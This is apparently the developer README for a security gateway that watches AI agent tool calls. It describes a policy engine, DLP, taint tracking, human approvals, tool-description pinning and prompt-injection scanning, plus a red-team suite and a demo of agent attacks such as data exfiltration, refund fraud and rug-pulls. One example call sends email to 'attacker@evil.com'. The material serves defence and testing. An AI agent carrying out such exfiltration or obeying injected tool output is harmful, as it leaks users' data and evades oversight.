# AgentShield backend (gateway)

Python 3.11 · FastAPI · SQLAlchemy 2.0 · pydantic v2. This is the gateway
that every agent tool call goes through, plus the mock tools it protects, the
red-team suite and the scripted demo agent.

Endpoint shapes are defined in [`../docs/api-contract.md`](../docs/api-contract.md)
and not repeated here. The overall design is in
[`../docs/architecture.md`](../docs/architecture.md).

## Run it

```powershell
cd backend
python -m venv .venv
.venv\Scripts\pip install -r requirements-dev.txt
.venv\Scripts\uvicorn app.main:app --reload --port 8700
```

bash: use `.venv/bin/...` instead of `.venv\Scripts\...`.

- API docs (Swagger UI): http://localhost:8700/docs
- Health: http://localhost:8700/v1/health
- Database: SQLite file `backend/agentshield.db`, created on first start, with
  four demo agents, their policies and tool pins seeded.
- Settings: `AGENTSHIELD_*` environment variables, read from the root `.env`,
  then `backend/.env` (wins), then the real environment (wins over both); the
  full table and the prod rules are in the
  [root README](../README.md#configuration).

Other entry points (run from `backend/`):

| Command | What it does |
|---|---|
| `.venv\Scripts\python -m demo_agent.run_scenario --base-url http://localhost:8700` | plays the 4-agent demo story against a running gateway |
| `.venv\Scripts\python -m redteam.runner` | runs the ablation (5 layer configurations), prints ASR / Held / utility / FPR / p95 per configuration, writes `redteam/reports/latest.json` |
| `.venv\Scripts\python -m redteam.runner --max-asr 0` | same, exits 1 if Full AgentShield lets any attack through (CI gate) |
| `.venv\Scripts\python -m pytest -q` | 455 tests, each on its own throw-away database |
| `.venv\Scripts\ruff check .` and `.venv\Scripts\ruff format --check .` | lint and format check (CI runs both) |

## Folder layout

```
backend/
├── app/
│   ├── main.py            create_app(settings): wires state, middleware, routers
│   ├── seed.py            demo agents + policies (empty DB only), tool pins (every start)
│   ├── isolated.py        throw-away in-memory gateways (red-team runner, live demo, playground sandboxes)
│   ├── core/
│   │   ├── config.py      Settings (AGENTSHIELD_* env vars)
│   │   ├── logging.py     get_logger, request-ID filter, text/JSON formatters
│   │   ├── security.py    API key generation/hashing, admin token check
│   │   ├── clock.py       fixed-width ISO-8601 UTC timestamps
│   │   ├── stats.py       p95 helper shared by the stats endpoint and the runner
│   │   └── checksums.py   Verhoeff (Aadhaar) and Luhn (cards)
│   ├── db/
│   │   ├── models.py      Agent, PolicyVersion, AuditEntry, Approval, ToolPin
│   │   ├── session.py     engine, session factory, init_db (create_all)
│   │   └── queries.py     shared queries (active policy, violation counts, ...)
│   ├── gateway/           the pipeline and every layer (see below)
│   │   └── guards/        dlp.py (step 4), injection.py (step 7)
│   ├── demo/              live demo (dev/test only): scenarios, runner, scan, reset
│   ├── playground/        playground (dev/test only): catalog, explanations, sandbox runner, presets
│   ├── tools/
│   │   ├── mock_data.py   synthetic world: customers, orders, tickets, inbox, web pages
│   │   ├── handlers.py    tool implementations (deliberately without security checks)
│   │   └── registry.py    ToolSpec, capabilities, description hashes, trifecta helper
│   ├── schemas/           pydantic models for requests, responses and the policy language
│   └── api/
│       ├── deps.py        FastAPI dependencies (settings, registry, gateway, db)
│       ├── presenters.py  derived fields shared by several endpoints
│       └── routes/        one module per contract section
├── policies/              <agent>.yaml, loaded as version 1 when demo agents are seeded
├── redteam/               attacks.yaml, benign.yaml, injection_samples.yaml, runner.py
├── demo_agent/            run_scenario.py
└── tests/                 one test file per module + conftest.py fixtures
```

Mock tools hold no security logic on purpose: protection is the gateway's
job. Each `create_app()` builds its own mock world and tool registry
(`app.state`), so tests and red-team runs never share outboxes, refunds or
tampered descriptions.

## Live demo (dev/test only)

For presenting AgentShield to a manager or hackathon judges, `/v1/demo/*`
(contract section 8) runs the same scripted attack twice: **without**
AgentShield (an isolated in-memory gateway with every layer off, so the
damage is real but thrown away) and **with** it (the real gateway, so the
calls appear in live events, session replay and approvals).

| Endpoint | What it does | Code |
|---|---|---|
| `GET /v1/demo/scenarios` | the four attacks: `data-exfiltration`, `refund-fraud`, `rogue-agent`, `rug-pull` | `app/demo/scenarios.py` |
| `POST /v1/demo/scenarios/{id}/run` `{"protected": true}` | plays it; verdict, measured impact, per-step evidence | `app/demo/runner.py` |
| `POST /v1/demo/scan` `{"text": "..."}` | "try your own attack": injection score, revealed hidden text, DLP counts | `app/demo/scan.py` |
| `POST /v1/demo/reset` `{}` | wipes and re-seeds the database, mock world, rate limits and tampered tools; the new audit chain starts with `admin.demo_reset` | `app/demo/reset.py` |

```powershell
$api = "http://localhost:8700/v1/demo"
Invoke-RestMethod -Method Post "$api/reset" -ContentType application/json -Body '{}'
Invoke-RestMethod -Method Post "$api/scenarios/data-exfiltration/run" -ContentType application/json -Body '{"protected": false}'
Invoke-RestMethod -Method Post "$api/scenarios/data-exfiltration/run" -ContentType application/json -Body '{"protected": true}'
```

Protected runs use a fresh session id (`demo-exfil-4f2a`) and first unfreeze
the agent and restore tampered tool descriptions (audited, actor `demo`).
They do not reset taint; if leftover taint from an earlier run changed a
call, the verdict says so. `refund-fraud` leaves its ₹45,000 refund pending
in Approvals (the step's `approval_id`) so it can be denied live.

## Playground (dev/test only)

`/v1/playground/*` (contract section 9) lets a person send any tool call as
any agent, without the agent's API key, and read a plain-English sentence
per checkpoint. Mounted only in `dev`/`test`, behind the optional admin
token, like the live demo.

| Endpoint | What it does | Code |
|---|---|---|
| `GET /v1/playground/catalog` | agents with their allowed tools (active policy), tools with parameters and example arguments, the 7 switchable layers (`enabled` from the settings), the 8 checkpoints | `app/playground/catalog.py` |
| `GET /v1/playground/presets` | 9 real-life cases with `expected_decision` per call | `app/playground/presets.py` |
| `POST /v1/playground/call` | one call; `layers` to switch layers off, `sandbox: true` to force the sandbox | `app/playground/runner.py`, `app/playground/explain.py` |
| `POST /v1/playground/sessions/{id}/reset` `{}` | forget a sandbox session | `app/playground/sessions.py` |

How a call runs (`runner.run_call`):

1. Validate: unknown agent or tool → 404; arguments checked against the
   tool's declared parameters (`validate_arguments` in
   `app/tools/registry.py`) → 422 with a readable message such as
   `'customer_id' is missing (required by issue_refund)`. The gateway itself
   does not use this check: for a real agent, bad arguments stay an
   ordinary step-6 tool error.
2. Every layer on and no `sandbox`: `Gateway.call_tool(...,
   auth_detail="playground acts as <agent> (dev only) · tier <tier>")` on the
   real gateway. It is a real, audited call.
3. Otherwise: the session's `IsolatedGateway` (`app/isolated.py`, the
   long-lived sibling of `isolated_app()`, built with the same `create_app`
   and `startup()`). `sync_from_real()` first copies the real agents and
   active policies, tampered descriptions and pins, and (for layer-off
   calls only) a real freeze; then this call's switches apply. For layer-off
   calls, `Gateway.precheck` (steps 2-5 dry, with taint) and `pin_status`
   work out `blocked_by_disabled_layer_would_be` / `would_be_step` /
   `would_be_outcome` before the call runs.
4. `explain.py` turns the steps into sentences and a summary.

Sandbox sessions (`PlaygroundSessions` on `app.state.playground`): at most
20, least recently used closed first; closed after 30 minutes idle (swept
lazily on the next lookup); one lock per session for the whole call; all
closed when the app shuts down.

```powershell
$api = "http://localhost:8700/v1/playground"
$call = '{"agent_id":"support-bot","tool":"send_email","arguments":{"to":["attacker@evil.com"],"subject":"x","body":"y"}'
(Invoke-RestMethod -Method Post "$api/call" -ContentType application/json -Body ($call + '}')).summary
# real gateway: Blocked at checkpoint 3 (Policy engine): support-bot may only email company.com addresses, ...
(Invoke-RestMethod -Method Post "$api/call" -ContentType application/json -Body ($call + ',"layers":{"policy":false}}')).summary
# sandbox: allowed; "...with all layers on it would have been blocked at checkpoint 3 (Policy engine)."
```

Tests: `tests/test_playground.py` (catalog, explanations, routing, sandbox
mirroring, every preset twice in fresh sandboxes, admin token, absent in
`prod`, quiet sandbox logging).

## How one tool call flows

`POST /v1/tools/call` (`app/api/routes/tools.py`) calls
`Gateway.call_tool()` in `app/gateway/pipeline.py`. Each step appends a
`Step` (fixed number and name from `app/gateway/steps.py`) to the response;
the call's `decision` and `layer` come from the **first** layer that failed.

| Step | What happens | Code |
|---|---|---|
| 1 Authenticate | `Authorization: Bearer as_...` → sha256 lookup → `Agent`; 401 otherwise | `gateway/auth.py` (`get_current_agent`), `core/security.py` |
| 2 Circuit breaker | frozen agent → blocked (always, even in monitor mode; steps 3-5 shown as skip); otherwise shows `closed (n/limit)` | `_breaker_step`, `gateway/breaker.py` |
| 3 Policy engine | deny list → default deny → rate limit → per-tool limits → `require_approval`; may transform arguments (row caps). `NaN`/`Infinity`/booleans as numbers and ambiguous URLs fail closed | `_policy_step`, `gateway/policy.py` (`evaluate_policy` is pure), `schemas/policy.py` |
| 4 Argument guard | DLP over every string/number argument **and dictionary key**; runs even if step 3 denied, so the replay shows every reason | `_dlp_step`, `gateway/guards/dlp.py` |
| (taint) | if this agent received a result scoring ≥ the flag threshold earlier in this session, or in any session within `taint.window_min` (default 30), outbound (`external_comm`) calls follow `taint.on_flagged_result`. Not evaluated by the simulator | `_taint_check`, `gateway/taint.py` |
| 5 Approval gate | `approve` from policy or taint → `Approval` row, response `pending_approval` | `_approval_step`, `_hold_for_approval`, `gateway/approvals.py` |
| 6 Execute | tool-description pin checked first (`gateway/pins.py`), then the handler runs | `_execute`, `tools/registry.py`, `tools/handlers.py` |
| 7 Result guard | `untrusted_output` tools: injection score, flag or quarantine, then wrap in `<untrusted_data>` | `_result_guard`, `gateway/guards/injection.py`, `gateway/spotlight.py` |
| 8 Audit | append a hash-chained `AuditEntry` (arguments stored with DLP findings redacted), log one summary line | `_record`, `gateway/audit.py` (`append_entry`) |

The `_name` helpers are methods of `Gateway` in `gateway/pipeline.py`;
`_pre_execution()` calls the step-2-to-5 helpers in order, so it reads like the
pipeline itself.

After a blocked call the breaker counts violations and may freeze the agent
(`trip_if_needed`). Owner alerts (flagged injection, approval needed, agent
frozen) go through `gateway/notifier.py`: a WARNING log line, plus Slack if a
webhook is set.

Two shared code paths are worth knowing:

- `Gateway._pre_execution()` runs steps 2 to 5. `POST /v1/policy/simulate`
  uses the same function with `dry_run=True`, so the simulator cannot disagree
  with real enforcement (it does not consume the rate limit and does not run
  steps 6 to 8).
- `Gateway.execute_approved()` runs steps 6 to 8 (the same `_execute`,
  `_result_guard` and `_record` helpers) when a human approves a held call.
  Before that, `approvals.approve()` claims the approval with a conditional
  `UPDATE ... WHERE status = 'pending'` (so it runs at most once, even with
  two approvers or two gateway processes) and re-checks that the agent's
  *current* policy still grants the tool (otherwise it is closed as denied
  and the approver gets 409). A poisoned result inside an approved call still
  taints the agent.

Modes and toggles: `AGENTSHIELD_ENFORCEMENT_MODE=monitor` turns would-be
blocks into `warn` steps with reasons prefixed `[monitor] would block: `.
`AGENTSHIELD_ENABLE_*` switch whole layers off (step status `skip`); only the
red-team runner should do that.

## How to add a new tool

1. **Handler**: add a function to `app/tools/handlers.py`. The first argument
   is the `MockWorld`; the others are the tool's arguments. Raise `ToolError`
   for bad input. If it needs data, add it to `app/tools/mock_data.py`
   (synthetic only, seeded, never real data).
2. **Spec**: add a `_spec(...)` entry to `default_specs()` in
   `app/tools/registry.py` with a clear description and honest
   capabilities (`private_data`, `untrusted_input`, `external_comm`,
   `financial`, `destructive`). Set `untrusted_output=True` if the result can
   contain text written by outsiders; that turns on the injection scan and
   spotlighting. The capabilities drive the trifecta score, taint and the
   stricter outbound DLP checks, so do not under-declare them.
3. **Pin**: nothing to do by hand. `ensure_tool_pins()` in `app/seed.py` pins
   every unpinned tool on start-up (trust on first use). If you later change
   the description of an existing tool, the gateway blocks it with layer
   `tool_pin` until someone re-pins it (`POST /v1/tools/{name}/pin` or the
   Tool pins card). That is the rug-pull protection working, not a bug.
   Changing only the capabilities does not change the pin (only the
   description is hashed); `da9148c` relied on that to make `reply_ticket`
   outbound without invalidating existing pins.
4. **Policy**: add the tool to `allow_tools` (or `require_approval`) of the
   agents that need it, plus any `limits`. Everything else denies it by
   default.
5. **Tests**: add handler and registry tests to `tests/test_tools.py`, and a
   pipeline test (allowed for the right agent, denied for others) to
   `tests/test_pipeline.py`. Consider an attack and a benign case in
   `redteam/` too.

The dashboard lists tools from `GET /v1/tools`, so no frontend change is
needed for a new tool.

## How to add a policy rule

Example: a new per-tool limit.

1. **Language**: add the field to `ToolLimits` (or the right model) in
   `app/schemas/policy.py`. Models are strict (`extra="forbid"`), so a typo in
   a YAML key fails loudly instead of silently granting access. Keep it that
   way.
2. **Evaluation**: add the check to `_check_limits()` in
   `app/gateway/policy.py` using `found.deny(...)` or `found.approve(...)`
   with a human-readable reason, a short step detail, the YAML rule text and an
   OWASP tag. Remember the order: deny always beats approve, and unparseable
   input must fail closed.
3. **Tests** in `tests/test_policy.py`: at least one allowed, one denied or
   approval case, and the edge (exactly at the limit). `evaluate_policy()` is
   a pure function, so most tests need no app or database.
4. **Docs**: update the policy YAML format in `docs/api-contract.md` in the
   same pull request, and the read-only Visual view in
   `frontend/src/components/agents/PolicyCard.tsx` if the new key should be
   shown there.
5. **Policies**: update `policies/*.yaml` if a demo agent should use it.
   Note that these files are loaded only when demo agents are first seeded.
   To apply a changed file to an existing database, either save it through
   the dashboard / `PUT /v1/agents/{id}/policy` (creates a new version) or
   delete `backend/agentshield.db` and restart.

## How to add a red-team case

Cases are YAML in `redteam/`; the runner needs no code change.

- **Attack** (`attacks.yaml`): an `id` (`ATK-0NN`), an OWASP `category`
  (`LLM01`, `LLM02`, `LLM06`, `LLM10`), a `title`, the `agent` (a demo agent
  id) and the `steps` a hijacked agent would make. Mark the harmful step with
  `malicious: true`. The attack succeeds if that step returns status `ok`, or
  meets `success_if` (for example `{rows_over: 20}` for scraping). Use
  templates such as `{{customers:20}}` or `{{aadhaar:C-1001}}` for synthetic
  values (see the header of `attacks.yaml`); never paste real data.
- **Benign task** (`benign.yaml`): steps with `expect: ok` or
  `expect: pending_approval`. Any block, flag or hold on an `ok` step counts as
  a false positive.
- **Injection sample** (`injection_samples.yaml`): `id`, `label`
  (`injection` or `benign`) and `text`. Hard benign cases (mails that
  *mention* instructions) are as valuable as new attacks.

Run `.venv\Scripts\python -m redteam.runner` and check the case in
`redteam/reports/latest.json`. If a new attack gets through Full AgentShield,
CI will fail (`--max-asr 0`): fix the gateway, do not weaken the case.
`tests/test_redteam.py` checks the suites' shape: ids must be unique and
the attack categories must be exactly the four above. A new OWASP category
therefore also needs the `Owasp` enum in `app/schemas/common.py` (and the
contract) and that test updated.

## Logging conventions

- Get a logger with `from app.core.logging import get_logger` and
  `logger = get_logger(__name__)`. Never use `print` in app code.
- Put structured data in `extra=`, not in the message:
  `logger.info("policy loaded", extra={"agent_id": agent.id, "version": 3})`.
  In text mode extras are printed as `key=value`; with
  `AGENTSHIELD_LOG_JSON=true` they become JSON fields.
- Lines logged inside a throw-away gateway (`app/isolated.py`: red-team
  runs, unprotected demo runs, playground sandboxes) carry `isolated=True`
  (a JSON field in JSON mode), and its start-up lines drop to DEBUG via
  `routine_level()`. Owner notifications from such a gateway are logged at
  INFO, not WARNING, because nobody is alerted; real alerts stay at
  WARNING. Filter on `isolated` to tell a simulated "tool call allowed"
  from a real one.
- Every line carries a request ID. The middleware in `app/main.py` takes
  `X-Request-ID` from the request if it matches `^[A-Za-z0-9-]{1,64}$`
  (anything else could forge log lines) or generates one, and returns it in
  the response header, so all lines of one tool call can be grepped together.
- Levels: `debug` for per-call internals, `info` for normal outcomes,
  `warning` for blocks, freezes, flagged injections and rejected logins,
  `error` for failures we cannot handle.
- **Never log PII or secret values**: log types and counts (the DLP guard
  logs "2 emails, 1 aadhaar", not the values), API keys only by their 7-char
  display prefix, and argument *names* rather than argument values. There is a
  test for the DLP case.
- **Never log credentials in URLs.** The Slack webhook URL is the secret
  itself: `configure_logging` keeps the `httpx`/`httpcore` loggers at WARNING,
  and the notifier logs only the exception type or HTTP status of a failed
  post. Apply the same rule to any new outbound integration.
- The audit log is not a log file but follows the same rule: `append_entry`
  stores arguments with every DLP-detected value replaced by
  `[REDACTED:<type>]` (recipients kept as evidence of where data was going).
- Logging must never fail a request: stdout escapes characters the console
  cannot encode (Windows cp1252 and `₹`).

## Database notes

- Tables are created with `Base.metadata.create_all` in the app's lifespan
  hook, not at import time, so importing `app.main` never touches your
  database.
- `create_all` creates missing tables but **does not add columns** to
  existing ones. After pulling a commit that changes `app/db/models.py`,
  delete `backend/agentshield.db` (it is gitignored) and restart; demo data is
  seeded again. Alembic migrations are planned and will be needed before any
  real deployment.
- Timestamps are fixed-width ISO-8601 UTC strings (`core/clock.py`), so they
  compare and sort the same on SQLite and Postgres.
- Audit entry ids are assigned by the writer and are part of the hashed
  content. Never insert, update or delete `audit_log` rows by hand: the chain
  verification will (correctly) report it as tampering.
- Audit chain key: with `AGENTSHIELD_AUDIT_HMAC_KEY` set, entry hashes are
  HMAC-SHA256 instead of SHA-256. The key reaches writers and the verifier
  through `Session.info` (set in `db/session.py`). Keep it outside the
  database; changing it makes existing entries fail verification, so start a
  new database (or keep the old key) when you set or rotate it.
- Postgres is used in Docker (`AGENTSHIELD_DATABASE_URL=postgresql+psycopg://...`);
  audit appends take a `pg_advisory_xact_lock` there so concurrent writers
  cannot fork the chain.
- Tests and the red-team runner build apps with their own SQLite databases
  (`tests/conftest.py`, in-memory for the runner).

## Security notes

- **Prod start-up checks.** With `AGENTSHIELD_ENVIRONMENT=prod`, `Settings`
  refuses to load unless `AGENTSHIELD_ADMIN_TOKEN` is set and
  `AGENTSHIELD_SEED_DEMO_DATA=false`; a missing `AGENTSHIELD_AUDIT_HMAC_KEY`
  logs a WARNING.
- **Demo keys are dev-only.** `as_demo_support_bot`, `as_demo_billing_agent`,
  `as_demo_research_agent` and `as_demo_devops_agent` are public (they are in
  git). They are created only when `AGENTSHIELD_SEED_DEMO_DATA=true` and the
  agents table is empty, which `prod` does not allow. Register real agents
  with `POST /v1/agents` (random 256-bit key, shown once, audited as
  `admin.agent_register`).
- **Leaked agent key.** There is no rotation or revocation endpoint yet:
  freeze the agent (`POST /v1/agents/{id}/freeze`) to cut the key off.
- **Admin token.** Dashboard endpoints are open unless
  `AGENTSHIELD_ADMIN_TOKEN` is set (only possible outside prod); then they
  need the `X-Admin-Token` header (compared in constant time). `/v1/health`
  stays open for container health checks. Names such as `decided_by`, `actor`
  and `updated_by` are free text sent by the dashboard and are not verified
  until real logins exist.
- **Dev-only endpoints.** `POST /v1/dev/tools/{name}/tamper` (rug-pull
  simulator) and `/v1/demo/*` (live demo; its reset wipes the audit log) are
  mounted only when `AGENTSHIELD_ENVIRONMENT` is `dev` or `test`.
  Use `prod` for real deployments.
- **Untrusted text.** Tool results from `untrusted_output` tools are attacker
  controlled. They are always spotlighted, even with the injection scanner
  disabled. The dashboard renders them as text only.
- **Fail closed.** When in doubt, a layer denies: unknown tools, unparseable
  amounts, taint without an approval gate, approvals that expire. Keep new
  code consistent with that.
- The Docker image runs as an unprivileged user (uid 10001).

Threats and residual risks are listed in
[`../docs/threat_model.md`](../docs/threat_model.md).
